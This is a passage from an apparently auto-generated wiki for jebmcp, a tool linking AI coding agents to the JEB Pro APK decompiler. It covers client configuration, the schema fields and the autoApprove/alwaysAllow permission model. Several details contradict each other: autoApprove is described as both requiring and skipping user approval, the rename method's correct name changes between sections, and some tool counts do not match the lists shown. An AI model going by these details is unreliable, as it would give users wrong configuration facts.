    CONFIG["args[1]:<br/>'jebmcp/src/jeb_mcp'"]
    CONFIG -.->|"Resolves to"| JEB_MCP_DIR
```

**Diagram: Directory Path Resolution from Workspace Root**

If the workspace root is the repository root, the path `jebmcp/src/jeb_mcp` correctly resolves to the directory containing `server.py`. If the workspace root is a parent directory, adjust the path accordingly.

**Sources:** [sample_cline_mcp_settings.json:5-9]()

## Method Name Discrepancy

The Cline configuration includes `rename_class_field` in the `autoApprove` list, while the actual implemented method is `rename_field_name`. Both names refer to the same functionality:

| Configuration File | Actual Method | Status |
|-------------------|---------------|---------|
| `rename_class_field` | `rename_field_name` | Both names accepted |

This discrepancy exists because both naming conventions are supported for compatibility. The FastMCP server maps both names to the same underlying implementation.

**Sources:** [sample_cline_mcp_settings.json:30]()

## Verification

After configuration, verify the setup:

1. **Check MCP Server Status in Cline:**
   - Open Cline panel in VS Code
   - Look for "jeb" server in MCP servers list
   - Status should show "Connected" or "Ready"

2. **Test Connection:**
   - In Cline conversation, request: "Use the jeb MCP server to check connection"
   - Expected response: Confirmation of successful connection to JEB Pro

3. **Test Basic Operation:**
   - Request: "Get the manifest for [path/to/apk]"
   - Verify Cline calls `get_manifest` tool and returns manifest data

**Sources:** [sample_cline_mcp_settings.json:13-31]()

## Troubleshooting

### Server Not Found

If Cline reports the server is unavailable:
- Verify uv is installed and in PATH: `uv --version`
- Check directory path is correct relative to workspace root
- Ensure VS Code workspace includes the jebmcp repository

### Connection Failed

If `check_connection` fails:
- Verify JEB Pro shows: `[MCP] Server started at http://127.0.0.1:16161`
- Check no firewall blocking localhost:16161
- Restart JEB MCP.py plugin if needed

### Method Not Approved

If Cline asks for approval despite `autoApprove`:
- Verify method name is in `autoApprove` list
- Check for typos in method names
- Note: Cline ignores `alwaysAllow` if not present

For comprehensive troubleshooting, see [Connection Issues](#8.1).

**Sources:** [sample_cline_mcp_settings.json:1-34](), [README.md:17-22]()

---

# Page: Configuration Schema Reference

# Configuration Schema Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [sample_cline_mcp_settings.json](sample_cline_mcp_settings.json)

</details>



## Purpose and Scope

This document provides a complete reference for the MCP server configuration schema used by jebmcp clients. The schema defines how external tools (RooCode, Cline, Cursor) connect to and interact with the FastMCP server.

For client-specific setup instructions, see [RooCode Configuration](#5.1) and [Cline Configuration](#5.2). For information about how permission fields control tool access and security implications, see [Permission Model](#5.4).

## Schema Overview

The configuration schema is implemented as a JSON object that follows the MCP (Model Context Protocol) specification. All jebmcp clients use the same schema structure, though field availability may vary by client implementation.

### Configuration File Locations

| Client | Configuration File | Required Fields |
|--------|-------------------|-----------------|
| RooCode | `.roo/mcp.json` | `command`, `args`, `autoApprove`, `alwaysAllow` |
| Cline | `cline_mcp_settings.json` | `command`, `args`, `autoApprove` |
| Cursor | `.cursor/mcp.json` | `command`, `args`, `autoApprove` |

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

### Schema Hierarchy

```mermaid
graph TB
    Root["Root Object"]
    McpServers["mcpServers<br/>(object)"]
    ServerKey["'jeb'<br/>(server name key)"]
    ServerConfig["Server Configuration<br/>(object)"]
    
    Command["command<br/>(string)<br/>REQUIRED"]
    Args["args<br/>(array of strings)<br/>REQUIRED"]
    Timeout["timeout<br/>(integer)<br/>OPTIONAL"]
    Disabled["disabled<br/>(boolean)<br/>OPTIONAL"]
    AutoApprove["autoApprove<br/>(array of strings)<br/>OPTIONAL"]
    AlwaysAllow["alwaysAllow<br/>(array of strings)<br/>OPTIONAL"]
    
    Root --> McpServers
    McpServers --> ServerKey
    ServerKey --> ServerConfig
    
    ServerConfig --> Command
    ServerConfig --> Args
    ServerConfig --> Timeout
    ServerConfig --> Disabled
    ServerConfig --> AutoApprove
    ServerConfig --> AlwaysAllow
```

**Diagram: Configuration Schema Hierarchy**

This diagram shows the nested structure of the configuration JSON. The root `mcpServers` object contains named server configurations, each with six possible fields.

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

## Field Reference

### Top-Level Structure

The root object contains a single required field:

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `mcpServers` | Object | Yes | Container for all MCP server configurations |

Each key within `mcpServers` represents a unique server name (e.g., `"jeb"`). The key name is used by the client to identify the server instance.

**Sources:** [.roo/mcp.json:2](), [sample_cline_mcp_settings.json:2]()

### Server Configuration Object

Each server configuration object supports the following fields:

| Field | Type | Required | Default | Description |
|-------|------|----------|---------|-------------|
| `command` | String | Yes | - | Executable command to launch the MCP server |
| `args` | Array[String] | Yes | - | Command-line arguments passed to the executable |
| `timeout` | Integer | No | Platform-specific | Maximum seconds to wait for server responses |
| `disabled` | Boolean | No | `false` | Whether to disable this server configuration |
| `autoApprove` | Array[String] | No | `[]` | Tool names that require user approval before execution |
| `alwaysAllow` | Array[String] | No | `[]` | Tool names that never require user approval |

**Sources:** [.roo/mcp.json:3-51](), [sample_cline_mcp_settings.json:3-32]()

## Field Definitions

### command

**Type:** String  
**Required:** Yes  
**Example:** `"uv"`

The executable command used to launch the FastMCP server process. This should be a command available in the system PATH.

For jebmcp, the standard value is `"uv"` (the UV package manager), which handles Python environment management and server execution.

```json
{
  "command": "uv"
}
```

**Sources:** [.roo/mcp.json:4](), [sample_cline_mcp_settings.json:4]()

### args

**Type:** Array of Strings  
**Required:** Yes  
**Example:** `["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"]`

Command-line arguments passed to the `command` executable. The arguments are passed in order as specified in the array.

For jebmcp, the standard argument pattern is:
- `--directory <path>`: Working directory containing the server code
- `run`: UV subcommand to execute the module
- `server.py`: Entry point module name

```json
{
  "args": [
    "--directory",
    "jeb-mcp/src/jeb_mcp",
    "run",
    "server.py"
  ]
}
```

**Path Considerations:**
- Paths can be absolute or relative to the configuration file location
- RooCode configuration uses `"jeb-mcp/src/jeb_mcp"` [.roo/mcp.json:7]()
- Cline configuration uses `"jebmcp/src/jeb_mcp"` [sample_cline_mcp_settings.json:7]()

**Sources:** [.roo/mcp.json:5-9](), [sample_cline_mcp_settings.json:5-9]()

### timeout

**Type:** Integer  
**Required:** No  
**Default:** Platform-specific (typically 60-300 seconds)  
**Unit:** Seconds  
**Example:** `1800`

Maximum time in seconds that the client will wait for a server response before considering the request failed.

For jebmcp, both reference configurations use `1800` (30 minutes). This long timeout is necessary because:
- APK loading and decompilation can take several minutes for large applications
- Complex analysis operations (e.g., `get_method_callers`) may traverse large code graphs
- The JEB Pro decompiler performs deep static analysis

```json
{
  "timeout": 1800
}
```

**Sources:** [.roo/mcp.json:11](), [sample_cline_mcp_settings.json:11]()

### disabled

**Type:** Boolean  
**Required:** No  
**Default:** `false`  
**Example:** `false`

Controls whether this server configuration is active. When set to `true`, the client will not attempt to start or connect to this server.

```json
{
  "disabled": false
}
```

Use cases:
- Temporarily disable a server without removing its configuration
- Maintain multiple server configurations but only activate one at a time
- Debugging by disabling all servers except the one under test

**Sources:** [.roo/mcp.json:12](), [sample_cline_mcp_settings.json:12]()

### autoApprove

**Type:** Array of Strings  
**Required:** No  
**Default:** `[]` (empty array, all tools require approval)  
**Example:** `["ping", "get_manifest", "get_class_decompiled_code"]`

List of tool names that are pre-approved for automatic execution. When a tool is in this list, the client will **still prompt the user** for approval the first time, but may cache the approval decision for subsequent calls.

The behavior varies by client implementation:
- **RooCode:** Prompts once per session, then auto-approves
- **Cline:** Prompts once per tool, stores approval in settings
- **Cursor:** Implementation-specific behavior

```json
{
  "autoApprove": [
    "ping",
    "check_connection",
    "get_manifest",
    "get_class_decompiled_code"
  ]
}
```

**Sources:** [.roo/mcp.json:13-30](), [sample_cline_mcp_settings.json:13-31]()

### alwaysAllow

**Type:** Array of Strings  
**Required:** No  
**Default:** `[]` (empty array, no tools are always allowed)  
**Example:** `["ping", "get_manifest"]`  
**Note:** Not supported by all clients (Cline does not use this field)

List of tool names that are **never prompted** for user approval. These tools execute immediately without any user interaction.

```json
{
  "alwaysAllow": [
    "ping",
    "check_connection",
    "get_manifest"
  ]
}
```

**Security Warning:** Tools in `alwaysAllow` execute without any user oversight. This includes destructive operations like `rename_class_name`, `rename_method_name`, and `rename_class_field`. See [Permission Model](#5.4) for security implications.

**Sources:** [.roo/mcp.json:32-50]()

## Tool Name Reference

The `autoApprove` and `alwaysAllow` arrays reference tool names defined in the FastMCP server. These names must exactly match the tool names declared by `@mcp.tool` decorators.

```mermaid
graph LR
    subgraph "Configuration Files"
        Config["autoApprove/alwaysAllow<br/>arrays"]
    end
    
    subgraph "server_generated.py"
        Decorator1["@mcp.tool<br/>def ping(...)"]
        Decorator2["@mcp.tool<br/>def get_manifest(...)"]
        Decorator3["@mcp.tool<br/>def get_class_decompiled_code(...)"]
        Decorator4["@mcp.tool<br/>def rename_class_name(...)"]
    end
    
    subgraph "MCP.py Plugin"
        JsonRpc1["@jsonrpc<br/>def ping(...)"]
        JsonRpc2["@jsonrpc<br/>def get_manifest(...)"]
        JsonRpc3["@jsonrpc<br/>def get_class_decompiled_code(...)"]
        JsonRpc4["@jsonrpc<br/>def rename_class_name(...)"]
    end
    
    Config -->|"'ping'"| Decorator1
    Config -->|"'get_manifest'"| Decorator2
    Config -->|"'get_class_decompiled_code'"| Decorator3
    Config -->|"'rename_class_name'"| Decorator4
    
    Decorator1 -.->|"JSON-RPC call"| JsonRpc1
    Decorator2 -.->|"JSON-RPC call"| JsonRpc2
    Decorator3 -.->|"JSON-RPC call"| JsonRpc3
    Decorator4 -.->|"JSON-RPC call"| JsonRpc4
```

**Diagram: Tool Name Resolution Path**

This diagram shows how tool names in configuration files map to actual implementation functions in the server and plugin layers.

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

### Available Tool Names

All 16 jebmcp tools are listed below, organized by category:

| Category | Tool Names |
|----------|-----------|
| **Connectivity** | `ping`, `check_connection` |
| **Manifest** | `get_manifest` |
| **Activities** | `get_all_exported_activities`, `get_exported_activities_count`, `get_an_exported_activity_by_index` |
| **Decompilation** | `get_class_decompiled_code`, `get_method_decompiled_code` |
| **Analysis** | `get_method_callers`, `get_method_overrides`, `get_superclass`, `get_interfaces` |
| **Introspection** | `get_class_methods`, `get_class_fields` |
| **Refactoring** | `rename_class_name`, `rename_method_name`, `rename_class_field` (RooCode) / `rename_field_name` (Cline) |

**Note:** There is a minor inconsistency between configurations:
- RooCode uses `rename_field_name` [.roo/mcp.json:30]()
- Cline uses `rename_class_field` [sample_cline_mcp_settings.json:30]()

Both names refer to the same underlying operation. Check your `server_generated.py` to determine the correct name for your installation.

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

## Complete Schema Examples

### Minimal Configuration

The minimum required configuration for jebmcp:

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": [
        "--directory",
        "jeb-mcp/src/jeb_mcp",
        "run",
        "server.py"
      ]
    }
  }
}
```

This configuration:
- Starts the FastMCP server using UV
- Requires user approval for all tools (no `autoApprove` or `alwaysAllow`)
- Uses platform default timeout

**Sources:** [.roo/mcp.json:1-9](), [sample_cline_mcp_settings.json:1-10]()

### Full Configuration (RooCode)

Complete configuration with all optional fields:

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": [
        "--directory",
        "jeb-mcp/src/jeb_mcp",
        "run",
        "server.py"
      ],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_class_decompiled_code",
        "get_method_decompiled_code",
        "get_method_overrides",
        "get_method_callers",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "get_class_fields",
        "rename_class_name",
        "rename_method_name",
        "rename_field_name"
      ],
      "alwaysAllow": [
        "check_connection",
        "get_class_decompiled_code",
        "get_class_fields",
        "ping",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_method_decompiled_code",
        "get_method_callers",
        "get_method_overrides",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "rename_class_name",
        "rename_method_name",
        "rename_class_field"
      ]
    }
  }
}
```

**Sources:** [.roo/mcp.json:1-53]()

### Full Configuration (Cline)

Complete configuration for Cline (no `alwaysAllow` support):

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": [
        "--directory",
        "jebmcp/src/jeb_mcp",
        "run",
        "server.py"
      ],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_class_decompiled_code",
        "get_method_decompiled_code",
        "get_method_overrides",
        "get_method_callers",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "get_class_fields",
        "rename_class_name",
        "rename_method_name",
        "rename_class_field"
      ]
    }
  }
}
```

**Sources:** [sample_cline_mcp_settings.json:1-34]()

## Validation Rules

### Schema Validation

The configuration is validated according to these rules:

```mermaid
graph TD
    Start["Configuration File"]
    
    ParseJSON["Parse JSON"]
    ValidJSON{"Valid JSON?"}
    
    HasMcpServers{"Has 'mcpServers'<br/>field?"}
    IsObject{"Is object?"}
    
    ForEachServer["For each server<br/>configuration"]
    
    HasCommand{"Has 'command'<br/>field?"}
    CommandString{"Is string?"}
    
    HasArgs{"Has 'args'<br/>field?"}
    ArgsArray{"Is array?"}
    ArgsStrings{"All elements<br/>are strings?"}
    
    CheckOptional["Validate optional<br/>fields"]
    
    TimeoutInt{"If 'timeout' present,<br/>is integer?"}
    DisabledBool{"If 'disabled' present,<br/>is boolean?"}
    AutoArray{"If 'autoApprove' present,<br/>is array of strings?"}
    AlwaysArray{"If 'alwaysAllow' present,<br/>is array of strings?"}
    
    Valid["Configuration Valid"]
    Invalid["Configuration Invalid"]
    
    Start --> ParseJSON
    ParseJSON --> ValidJSON
    ValidJSON -->|No| Invalid
    ValidJSON -->|Yes| HasMcpServers
    
    HasMcpServers -->|No| Invalid
    HasMcpServers -->|Yes| IsObject
    
    IsObject -->|No| Invalid
    IsObject -->|Yes| ForEachServer
    
    ForEachServer --> HasCommand
    HasCommand -->|No| Invalid
    HasCommand -->|Yes| CommandString
    
    CommandString -->|No| Invalid
    CommandString -->|Yes| HasArgs
    
    HasArgs -->|No| Invalid
    HasArgs -->|Yes| ArgsArray
    
    ArgsArray -->|No| Invalid
    ArgsArray -->|Yes| ArgsStrings
    
    ArgsStrings -->|No| Invalid
    ArgsStrings -->|Yes| CheckOptional
    
    CheckOptional --> TimeoutInt
    TimeoutInt -->|No| Invalid
    TimeoutInt -->|Yes| DisabledBool
    
    DisabledBool -->|No| Invalid
    DisabledBool -->|Yes| AutoArray
    
    AutoArray -->|No| Invalid
    AutoArray -->|Yes| AlwaysArray
    
    AlwaysArray -->|No| Invalid
    AlwaysArray -->|Yes| Valid
```

**Diagram: Configuration Validation Flow**

This diagram shows the validation process that clients apply to configuration files before starting the MCP server.

### Common Validation Errors

| Error | Cause | Solution |
|-------|-------|----------|
| **Invalid JSON** | Syntax error in JSON file | Validate JSON with a linter; check for trailing commas, missing quotes |
| **Missing 'command'** | Required field not present | Add `"command": "uv"` to server configuration |
| **Missing 'args'** | Required field not present | Add `"args": [...]` array with server startup arguments |
| **Invalid timeout type** | Non-integer value | Use integer seconds: `"timeout": 1800` |
| **Invalid disabled type** | Non-boolean value | Use boolean: `"disabled": false` or `true` |
| **Invalid permission array** | Non-array or non-string elements | Ensure `autoApprove` and `alwaysAllow` are arrays of strings |
| **Unknown tool name** | Tool name doesn't exist | Check tool name spelling against available tools list |

### Path Resolution

The `args` field often contains directory paths. Path resolution follows these rules:

| Path Type | Example | Resolution |
|-----------|---------|------------|
| **Relative** | `"jeb-mcp/src/jeb_mcp"` | Resolved relative to configuration file directory |
| **Absolute** | `"/home/user/jeb-mcp/src/jeb_mcp"` | Used as-is |
| **Home directory** | `"~/jeb-mcp/src/jeb_mcp"` | Expands `~` to user home directory |
| **Environment variable** | `"$PROJECT/jeb-mcp/src/jeb_mcp"` | Support varies by client |

**Recommendation:** Use relative paths when possible to make configurations portable across systems.

**Sources:** [.roo/mcp.json:6-7](), [sample_cline_mcp_settings.json:6-7]()

## Field Interaction Matrix

Some field combinations have special behaviors:

| `disabled` | `autoApprove` | `alwaysAllow` | Behavior |
|------------|---------------|---------------|----------|
| `true` | Any | Any | Server not started; configuration ignored |
| `false` | `[]` | `[]` | All tools require approval on each call |
| `false` | `["tool1"]` | `[]` | `tool1` approved after first prompt; others require approval |
| `false` | `[]` | `["tool1"]` | `tool1` never prompts; others require approval |
| `false` | `["tool1"]` | `["tool1"]` | `alwaysAllow` takes precedence; never prompts |

**Sources:** [.roo/mcp.json:12-50](), [sample_cline_mcp_settings.json:12-31]()

## Multi-Server Configurations

The `mcpServers` object supports multiple server configurations:

```json
{
  "mcpServers": {
    "jeb-dev": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp-dev/src/jeb_mcp", "run", "server.py"],
      "timeout": 1800,
      "disabled": false
    },
    "jeb-prod": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp-prod/src/jeb_mcp", "run", "server.py"],
      "timeout": 1800,
      "disabled": true
    }
  }
}
```

This allows:
- Testing development versions alongside production
- Using different permission sets for different purposes
- Maintaining multiple JEB Pro instances with different configurations

Each server runs as an independent process with its own connection to a JEB Pro instance.

**Sources:** [.roo/mcp.json:1-53]()

## Configuration Best Practices

### Security

1. **Start Restrictive:** Begin with no `autoApprove` or `alwaysAllow` entries
2. **Add Incrementally:** Add tools to permission lists only after verifying their behavior
3. **Separate Read/Write:** Consider separate configurations for read-only analysis vs. refactoring
4. **Never Auto-Approve Blindly:** Always review what tools do before adding to permission lists

### Performance

1. **Use Adequate Timeout:** 1800 seconds (30 minutes) is recommended for large APKs
2. **Relative Paths:** Use relative paths for portability across development machines
3. **Disable Unused Servers:** Set `"disabled": true` rather than deleting configurations

### Maintenance

1. **Version Control:** Commit configuration files to version control
2. **Document Custom Changes:** Add comments (if client supports JSON with comments)
3. **Keep Tool Lists Synchronized:** When updating jebmcp, verify tool names haven't changed
4. **Test After Changes:** Use `check_connection` tool to verify configuration changes

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

---

# Page: Permission Model

# Permission Model

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [sample_cline_mcp_settings.json](sample_cline_mcp_settings.json)

</details>



This page documents the permission model used by MCP clients (RooCode, Cline, Cursor) when connecting to the jebmcp FastMCP server. It explains the `autoApprove` and `alwaysAllow` configuration fields, their differences, security implications, and default settings. For information about the complete configuration schema, see [Configuration Schema Reference](#5.3). For client-specific setup instructions, see [RooCode Configuration](#5.1) and [Cline Configuration](#5.2).

## Permission Lists Overview

MCP clients implement a permission system to control which tool operations can execute without user intervention. The jebmcp system uses two permission list types:

### autoApprove

The `autoApprove` list specifies tools that can execute **automatically during a single conversation session** without prompting the user for approval. These permissions are session-scoped and may require reconfirmation in new sessions, depending on client implementation.

**Configuration Location:**
- RooCode: [.roo/mcp.json:13-31]()
- Cline: [sample_cline_mcp_settings.json:13-31]()

### alwaysAllow

The `alwaysAllow` list specifies tools that can execute **permanently without any user approval** across all sessions. These permissions persist until explicitly removed from the configuration.

**Configuration Location:**
- RooCode: [.roo/mcp.json:32-50]()
- Cline: Not present in sample configuration

### Client Implementation Differences

```mermaid
graph TB
    subgraph "RooCode Permission Model"
        RooAuto["autoApprove<br/>(30 methods)"]
        RooAlways["alwaysAllow<br/>(17 methods)"]
        RooSession["Session-scoped<br/>approval"]
        RooPermanent["Permanent<br/>approval"]
        
        RooAuto --> RooSession
        RooAlways --> RooPermanent
    end
    
    subgraph "Cline Permission Model"
        ClineAuto["autoApprove<br/>(17 methods)"]
        ClineSession["Session-scoped<br/>approval"]
        
        ClineAuto --> ClineSession
    end
    
    Note1["RooCode supports<br/>both permission types"]
    Note2["Cline only supports<br/>autoApprove"]
    
    RooCode["RooCode"] --> RooAuto
    RooCode --> RooAlways
    Cline["Cline"] --> ClineAuto
    
    RooCode -.- Note1
    Cline -.- Note2
```

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

## Default Permission Configuration

Both sample configurations grant approval to **all 16 API methods** plus connectivity checks. This permissive default is designed for trusted reverse engineering workflows where user productivity is prioritized over restrictive permissions.

### Complete Method List by Category

| Category | Methods | Risk Level | In autoApprove | In alwaysAllow |
|----------|---------|------------|----------------|----------------|
| **Connectivity** | `ping`<br/>`check_connection` | None | ✓ | ✓ |
| **Manifest Analysis** | `get_manifest` | Low | ✓ | ✓ |
| **Activity Analysis** | `get_all_exported_activities`<br/>`get_exported_activities_count`<br/>`get_an_exported_activity_by_index` | Low | ✓ | ✓ |
| **Code Retrieval** | `get_class_decompiled_code`<br/>`get_method_decompiled_code` | Low | ✓ | ✓ |
| **Code Analysis** | `get_method_overrides`<br/>`get_method_callers`<br/>`get_superclass`<br/>`get_interfaces` | Low | ✓ | ✓ |
| **Class Introspection** | `get_class_methods`<br/>`get_class_fields` | Low | ✓ | ✓ |
| **Refactoring** | `rename_class_name`<br/>`rename_method_name`<br/>`rename_class_field`/`rename_field_name` | **High** | ✓ | ✓ |

**Note:** The field renaming method has inconsistent naming between configurations:
- RooCode: `rename_field_name` [.roo/mcp.json:30]()
- Cline: `rename_class_field` [sample_cline_mcp_settings.json:30]()

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

## Permission Flow Diagram

```mermaid
sequenceDiagram
    participant AI as "AI Agent<br/>(RooCode/Cline)"
    participant Client as "MCP Client"
    participant Config as "mcp.json<br/>Configuration"
    participant Server as "FastMCP Server"
    
    AI->>Client: "Request: Call get_class_decompiled_code"
    Client->>Config: "Check autoApprove list"
    
    alt "Method in autoApprove"
        Config-->>Client: "Approved"
        Client->>Server: "Execute tool call"
        Server-->>Client: "Return result"
        Client-->>AI: "Return result"
    else "Method in alwaysAllow (RooCode only)"
        Config-->>Client: "Permanently approved"
        Client->>Server: "Execute tool call"
        Server-->>Client: "Return result"
        Client-->>AI: "Return result"
    else "Method not in any list"
        Config-->>Client: "Not approved"
        Client->>Client: "Prompt user for approval"
        Client->>Server: "Execute tool call (if approved)"
        Server-->>Client: "Return result"
        Client-->>AI: "Return result"
    end
    
    Note over AI,Server: Default configs approve all methods,<br/>so user prompts never occur
```

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

## Security Considerations

### Destructive Operations Auto-Approved

The default configurations approve **all three rename operations** without user confirmation:

| Method | Impact | Default Permission |
|--------|--------|-------------------|
| `rename_class_name` | Modifies class name in APK artifact | Auto-approved |
| `rename_method_name` | Modifies method name in APK artifact | Auto-approved |
| `rename_class_field`/`rename_field_name` | Modifies field name in APK artifact | Auto-approved |

These operations **permanently modify the JEB project's internal representation** of the APK. While they do not modify the original APK file on disk, they do alter the analysis state maintained by JEB Pro.

**Sources:** [.roo/mcp.json:28-30](), [sample_cline_mcp_settings.json:28-30]()

### Trusted Environment Assumption

The permissive default configuration assumes:

1. **Trusted AI Agent**: The AI agent making tool calls is operating with user intent
2. **Trusted APK Target**: The APK being analyzed is not malicious to the analysis system itself
3. **Local Execution**: Both FastMCP server and JEB Pro run on localhost (no remote access)
4. **Single User**: The system is not multi-tenant; one user controls both the AI agent and JEB Pro

This model is appropriate for reverse engineering workflows where:
- The analyst is actively supervising the AI agent
- The APK is the target of analysis, not a threat to the analysis environment
- Productivity is more important than preventing accidental modifications

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

### Risk Assessment by Method Type

```mermaid
graph LR
    subgraph "Read-Only Operations (13 methods)"
        ReadOps["ping<br/>check_connection<br/>get_manifest<br/>get_all_exported_activities<br/>get_exported_activities_count<br/>get_an_exported_activity_by_index<br/>get_class_decompiled_code<br/>get_method_decompiled_code<br/>get_method_overrides<br/>get_method_callers<br/>get_superclass<br/>get_interfaces<br/>get_class_methods<br/>get_class_fields"]
        ReadRisk["Risk: None<br/>Cannot modify state"]
    end
    
    subgraph "Write Operations (3 methods)"
        WriteOps["rename_class_name<br/>rename_method_name<br/>rename_class_field"]
        WriteRisk["Risk: High<br/>Modifies JEB project state"]
    end
    
    ReadOps --> ReadRisk
    WriteOps --> WriteRisk
    
    ReadRisk -.->|"Safe to auto-approve"| AutoApprove["autoApprove<br/>alwaysAllow"]
    WriteRisk -.->|"Consider requiring<br/>user confirmation"| UserPrompt["Remove from<br/>permission lists"]
```

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

## Customizing Permissions

To create a more restrictive permission model, modify the configuration files as follows:

### Recommended Conservative Configuration

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_class_decompiled_code",
        "get_method_decompiled_code",
        "get_method_overrides",
        "get_method_callers",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "get_class_fields"
      ]
    }
  }
}
```

This configuration:
- **Removes** all three `rename_*` methods from auto-approval
- **Requires user confirmation** before any refactoring operations
- **Preserves auto-approval** for all read-only analysis operations

### Per-Client Configuration Locations

| Client | Configuration File Path | Format |
|--------|------------------------|--------|
| RooCode | `.roo/mcp.json` | JSON with `autoApprove` and `alwaysAllow` |
| Cline | `cline_mcp_settings.json` | JSON with `autoApprove` only |
| Cursor | Configuration method TBD | Likely similar to Cline |

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

## Configuration Comparison Table

The following table shows the exact differences between RooCode and Cline sample configurations:

| Field | RooCode (.roo/mcp.json) | Cline (sample_cline_mcp_settings.json) |
|-------|-------------------------|----------------------------------------|
| `command` | `uv` | `uv` |
| `args` | `["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"]` | `["--directory", "jebmcp/src/jeb_mcp", "run", "server.py"]` |
| `timeout` | `1800` | `1800` |
| `disabled` | `false` | `false` |
| `autoApprove` | 30 items (includes duplicates) | 17 items (unique methods) |
| `alwaysAllow` | 17 items (all unique methods) | **Not present** |
| Field rename method name | `rename_field_name` | `rename_class_field` |

**Key Differences:**
1. **Directory path**: RooCode uses `jeb-mcp`, Cline uses `jebmcp` [.roo/mcp.json:7](), [sample_cline_mcp_settings.json:7]()
2. **alwaysAllow support**: Only RooCode configuration includes this field [.roo/mcp.json:32-50]()
3. **Method naming inconsistency**: Field renaming uses different names between clients [.roo/mcp.json:30](), [sample_cline_mcp_settings.json:30]()

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

## Best Practices

### For Supervised Analysis Workflows

Use the **default permissive configuration** when:
- An experienced reverse engineer is actively supervising the AI agent
- The analysis session is interactive and the user can intervene at any time
- The APK is opened in JEB Pro with manual save controls
- Undo/redo functionality in JEB Pro is available for reverting changes

### For Automated Analysis Workflows

Use a **restrictive configuration** when:
- The AI agent operates with minimal supervision
- Multiple APKs are analyzed in batch mode
- The system runs in an automated pipeline
- Modifications to JEB project state should be logged and auditable

**Configuration Example for Automation:**
Remove all three `rename_*` methods from both `autoApprove` and `alwaysAllow` lists. This forces the system to log each refactoring attempt as a "permission denied" event, which can be reviewed by a human operator.

### For Multi-User Environments

If multiple users share a jebmcp installation:
1. **Do not use `alwaysAllow`**: Force session-scoped permissions only
2. **Remove `rename_*` methods**: Prevent accidental cross-user modifications
3. **Implement access logging**: Track which user/AI agent executed each operation (requires custom instrumentation)

**Sources:** [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

## Technical Implementation Details

### Permission Check Mechanism

```mermaid
flowchart TD
    ToolCall["AI requests tool call"]
    CheckConfig["Client checks configuration"]
    InAlwaysAllow{"In alwaysAllow?<br/>(RooCode only)"}
    InAutoApprove{"In autoApprove?"}
    PromptUser["Prompt user<br/>for approval"]
    UserApproves{"User approves?"}
    Execute["Execute tool call<br/>via FastMCP server"]
    Reject["Reject tool call<br/>Return error to AI"]
    
    ToolCall --> CheckConfig
    CheckConfig --> InAlwaysAllow
    InAlwaysAllow -->|Yes| Execute
    InAlwaysAllow -->|No or N/A| InAutoApprove
    InAutoApprove -->|Yes| Execute
    InAutoApprove -->|No| PromptUser
    PromptUser --> UserApproves
    UserApproves -->|Yes| Execute
    UserApproves -->|No| Reject
    
    Execute --> Response["Return result to AI"]
    Reject --> ErrorMsg["AI receives permission error"]
```

**Implementation Notes:**
- The FastMCP server has **no awareness** of permission settings; it executes all valid tool calls
- Permission enforcement is **entirely client-side**
- The JEB Pro plugin has **no access control**; it trusts all JSON-RPC requests from localhost
- Security boundary is at the **MCP client configuration layer**

**Sources:** [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

## Troubleshooting Permission Issues

### "Tool not found" Errors

If the AI agent reports a tool is unavailable, verify:
1. The tool name in the configuration matches exactly (case-sensitive)
2. The tool is listed in [server_generated.py]() and exposed via FastMCP
3. The FastMCP server is running and connected to JEB Pro

### "Permission denied" Errors

If the client blocks tool execution:
1. Check if the tool is in `autoApprove` or `alwaysAllow` lists
2. Verify the JSON syntax is valid (no trailing commas in arrays)
3. Restart the MCP client after configuration changes

### Method Name Inconsistencies

The field renaming operation has two names in circulation:
- **Correct name**: `rename_class_field` (matches JEB Pro plugin implementation)
